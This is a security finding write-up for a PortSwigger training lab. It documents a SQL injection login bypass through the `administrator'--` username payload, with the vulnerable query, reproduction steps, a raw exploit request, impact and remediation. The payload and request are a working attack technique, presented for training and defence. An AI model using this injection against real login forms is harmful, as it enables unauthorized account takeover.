# SQLI-002: SQL injection authentication bypass via login form

**Author:** Badal Singh
**Date:** 19/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** SQL injection vulnerability allowing login bypass

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-002 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, single-request payload, no filtering observed |
| CVSS 3.1 | 9.8, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected asset | `POST /login` on the shop application (`username` parameter) |
| WSTG | WSTG-ATHN-04, Testing for Bypassing Authentication Schema (v4.2, section 4.4.4) |
| Other references | CWE-89, CWE-287, OWASP Top 10 A05:2025 (Injection), OWASP Top 10 A07:2025 (Authentication Failures) |

## Description

The login form's `username` field is concatenated directly into a SQL query without parameterization. The query likely takes the form:

```sql
SELECT * FROM users WHERE username = '<username>' AND password = '<password>'
```

Submitting `administrator'--` as the username closes the string literal and comments out the rest of the query, including the password check:

```sql
SELECT * FROM users WHERE username = 'administrator'-- -' AND password = '<any value>'
```

This causes the query to return the `administrator` record regardless of the password supplied, and the application logs the attacker in as that user.

## Steps to reproduce

1. Submit the login form with username `administrator'--`, a request forgery token (`csrf`) taken from the login page, and any value for the password field, e.g. `random`.
2. The server responds `302 Found` with `Location: /my-account?id=administrator`, and sets a new session cookie for that account. See Figure 1.
3. Following the redirect loads the administrator's "My account" page, confirming the attacker is authenticated as `administrator` without knowing the real password. See Figure 2.

## Impact

An unauthenticated attacker can log in as any user, including the administrator, without knowing their password. This is a complete authentication bypass and results in full account takeover of the targeted user. Because the technique works against the login query directly, it is not limited to the administrator account and could be used against any known or guessed username.

## Evidence

![Figure 1: Burp Repeater request with the username field payload, and the 302 response redirecting to the administrator account with a new session cookie (CSRF token and session cookies redacted)](evidence/sqli-lab2-exploit.png)

*Figure 1: Burp Repeater request with the payload in the `username` field, and the server's `302` response redirecting to `/my-account?id=administrator` with a freshly issued session cookie. CSRF token and session cookie values redacted.*

![Figure 2: The administrator's My Account page, reached after following the redirect from the forged login](evidence/sqli-lab2-impact.png)

*Figure 2: The resulting "My Account" page, confirming the session belongs to the `administrator` user.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for the login query, as for all other database access.
- **Defense in depth:** implement account lockout or rate limiting on login attempts, use a password hashing scheme that does not depend on query structure, and log and alert on authentication queries that return unexpected row counts.

## Additional resources

- OWASP WSTG: Testing for Bypassing Authentication Schema (WSTG-ATHN-04)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-287: Improper Authentication
- PortSwigger Web Security Academy: SQL injection

## Raw request

CSRF token and session cookie values redacted.

```http
POST /login HTTP/2
Host: 0ae600070426bcaa83cf074900fc00b2.web-security-academy.net
Cookie: session=[REDACTED]
Content-Length: 79
Content-Type: application/x-www-form-urlencoded

csrf=[REDACTED]&username=administrator'--&password=random
```

Response:

```http
HTTP/2 302 Found
Location: /my-account?id=administrator
Set-Cookie: session=[REDACTED]; Secure; HttpOnly; SameSite=None
```
